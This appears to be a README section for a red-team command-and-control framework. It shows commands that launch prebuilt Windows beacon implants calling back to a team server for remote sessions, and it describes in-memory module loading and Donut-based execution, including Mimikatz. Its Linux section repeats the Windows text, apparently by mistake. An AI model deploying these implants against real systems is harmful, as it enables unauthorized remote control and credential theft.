# Windows Beacon

Windows Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2Implant), but a compiled version is provided in ./Release/Beacons and ./Release/Modules to be able to use it directly.

![image](https://github.com/user-attachments/assets/74474986-f5d1-45d6-8c4f-f1ec8f079aba)

To launch a beacon available in WindowsBeacons use the following syntax on a windows machine:  

```
.\BeaconHttp.exe IP_TEAMSERVER PORT_LISTENER http/https
.\BeaconHttp.exe 10.10.52.5 8443 https
.\BeaconHttp.exe 10.10.52.5 80 http
.\BeaconTcp.exe 10.10.52.5 4444
```

When the Beacon is started and connect to the TeamServer, a new session is started from where you can interact with the Beacon:

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/NewSession.png?raw=true)

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/SessionInteract.png?raw=true)

Windows beacon uses primarily windows API and start with no module loaded. Modules are loaded at runtime using "MemoryModule" project to load DLL sent by the TeamServer to the beacon.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/loadModule.png?raw=true)

AssemblyExec & Inject, that use Donut project, make it possible to launch EXE, DLL, managed or unmanaged directly from memory on the remote host.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/AssemblyExecMimikatz.png?raw=true)

# Linux Beacon

Windows Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2Implant), but a compiled version is provided in ./Release/Beacons and ./Release/Modules to be able to use it directly.
![image](https://github.com/user-attachments/assets/1263f421-f1ac-4997-88d3-1a1ee3dd9d60)

